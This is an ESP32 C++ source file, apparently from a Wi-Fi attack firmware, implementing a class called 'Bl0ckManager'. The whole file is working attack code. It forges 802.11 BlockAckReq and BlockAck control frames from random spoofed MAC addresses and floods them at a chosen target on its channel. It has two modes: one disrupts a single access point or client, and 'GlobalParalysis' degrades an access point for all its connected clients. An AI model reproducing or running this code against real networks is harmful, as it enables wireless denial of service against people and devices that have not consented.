#include "Bl0ckManager.hpp"
#include <esp_wifi.h>
#include <esp_random.h>
#include <esp_log.h>
#include <cstring>

namespace
{
    constexpr const char* kTag = "Bl0ck";
}

Bl0ckManager& Bl0ckManager::GetInstance()
{
    static Bl0ckManager instance;
    return instance;
}

MacAddress Bl0ckManager::RandomMac()
{
    MacAddress mac{};
    for (auto& b : mac.addr) b = static_cast<uint8_t>(esp_random());
    // Сбрасываем multicast-бит и ставим locally-administered - выглядит как
    // обычный unicast-адрес произвольного устройства, а не мультикаст-мусор.
    mac.addr[0] = static_cast<uint8_t>((mac.addr[0] & 0xFE) | 0x02);
    return mac;
}

void Bl0ckManager::SendBarFrame(const MacAddress& dest, const MacAddress& src)
{
    // Control-кадр BlockAckReq (type=01, subtype=1000): FC + Duration + RA + TA
    // + BAR Control (Basic, TID=0) + BAR Starting Sequence Control (FragNum=0, случайный SSN).
    uint8_t frame[20] = {
        0x84, 0x00,             // Frame Control: Control / BlockAckReq
        0x00, 0x00,             // Duration
        0, 0, 0, 0, 0, 0,       // RA (dest)
        0, 0, 0, 0, 0, 0,       // TA (src)
        0x00, 0x00,             // BAR Control: Basic BAR, TID 0
        0x00, 0x00               // BAR Starting Sequence Control: FragNum=0, SSN=random
    };

    memcpy(&frame[4], dest.addr, 6);
    memcpy(&frame[10], src.addr, 6);

    uint16_t ssn = static_cast<uint16_t>(esp_random() & 0x0FFF); // 12-битный SSN
    uint16_t startSeqControl = static_cast<uint16_t>(ssn << 4);  // младшие 4 бита - FragNum=0
    frame[18] = startSeqControl & 0xFF;
    frame[19] = (startSeqControl >> 8) & 0xFF;

    // en_sys_seq=false: это control-кадр без поля Sequence Control на той
    // позиции, где его ожидает автонумерация для management/data-кадров
    // (3 адреса + SeqCtrl на смещении 22) - у нас только 2 адреса и кадр
    // короче, так что с en_sys_seq=true драйвер писал бы за пределы буфера.
    // SSN у нас и так свой, случайный - автонумерация тут не нужна.
    esp_err_t err = esp_wifi_80211_tx(WIFI_IF_STA, frame, sizeof(frame), false);
    if (!firstFrameLogged_)
    {
        firstFrameLogged_ = true;
        ESP_LOGW(kTag, "BAR tx result: %s", esp_err_to_name(err));
    }
    packetsSent_.fetch_add(1);
}

void Bl0ckManager::SendBaFrame(const MacAddress& dest, const MacAddress& src)
{
    // Control-кадр BlockAck (type=01, subtype=1001) со сжатым (Compressed) битмапом:
    // FC + Duration + RA + TA + BA Control + BA Starting Sequence Control + 8-байтный битмап.
    uint8_t frame[28] = {
        0x94, 0x00,             // Frame Control: Control / BlockAck
        0x00, 0x00,             // Duration
        0, 0, 0, 0, 0, 0,       // RA (dest)
        0, 0, 0, 0, 0, 0,       // TA (src)
        0x04, 0x00,             // BA Control: Compressed Bitmap bit set, TID 0
        0x00, 0x00,             // BA Starting Sequence Control: FragNum=4, SSN=random
        0, 0, 0, 0, 0, 0, 0, 0   // BA Bitmap (64 бита, случайные)
    };

    memcpy(&frame[4], dest.addr, 6);
    memcpy(&frame[10], src.addr, 6);

    uint16_t ssn = static_cast<uint16_t>(esp_random() & 0x0FFF);
    uint16_t startSeqControl = static_cast<uint16_t>((ssn << 4) | 0x4); // FragNum=4
    frame[18] = startSeqControl & 0xFF;
    frame[19] = (startSeqControl >> 8) & 0xFF;

    for (int i = 0; i < 8; ++i)
    {
        frame[20 + i] = static_cast<uint8_t>(esp_random());
    }

    esp_err_t err = esp_wifi_80211_tx(WIFI_IF_STA, frame, sizeof(frame), false); // см. комментарий в SendBarFrame
    if (!firstFrameLogged_)
    {
        firstFrameLogged_ = true;
        ESP_LOGW(kTag, "BA tx result: %s", esp_err_to_name(err));
    }
    packetsSent_.fetch_add(1);
}

void Bl0ckManager::Start(Bl0ckMode mode, const MacAddress& targetMac, uint8_t channel)
{
    if (isAttacking_.load()) Stop();

    packetsSent_.store(0);
    firstFrameLogged_ = false;
    currentMode_ = mode;
    targetMac_ = targetMac;
    targetChannel_ = channel;

    isAttacking_.store(true);
    esp_wifi_set_channel(targetChannel_, WIFI_SECOND_CHAN_NONE);

    xTaskCreate(AttackTask, "Bl0ckTask", 3072, this, 2, &attackTaskHandle_);
}

void Bl0ckManager::Stop()
{
    if (!isAttacking_.load()) return;

    isAttacking_.store(false);

    if (attackTaskHandle_ != nullptr)
    {
        vTaskDelay(pdMS_TO_TICKS(50));
        if (attackTaskHandle_ != nullptr)
        {
            vTaskDelete(attackTaskHandle_);
            attackTaskHandle_ = nullptr;
        }
    }
    currentMode_ = Bl0ckMode::None;
}

void Bl0ckManager::AttackTask(void* arg)
{
    Bl0ckManager* manager = static_cast<Bl0ckManager*>(arg);

    while (manager->isAttacking_.load())
    {
        if (manager->currentMode_ == Bl0ckMode::SingleTarget)
        {
            // Bl0ck I: BAR с произвольным SSN сбивает окно переупорядочивания
            // ровно у этой цели (AP или конкретного клиента), не трогая остальных.
            manager->SendBarFrame(manager->targetMac_, RandomMac());
            manager->SendBaFrame(manager->targetMac_, RandomMac());
        }
        else if (manager->currentMode_ == Bl0ckMode::GlobalParalysis)
        {
            // Bl0ck II: BA-кадры адресуются самой точке доступа от имени
            // случайного (даже не ассоциированного) MAC - ломает логику
            // очередей AP сразу для всех подключённых клиентов.
            manager->SendBaFrame(manager->targetMac_, RandomMac());
        }

        vTaskDelay(pdMS_TO_TICKS(10));
    }

    manager->attackTaskHandle_ = nullptr;
    vTaskDelete(nullptr);
}
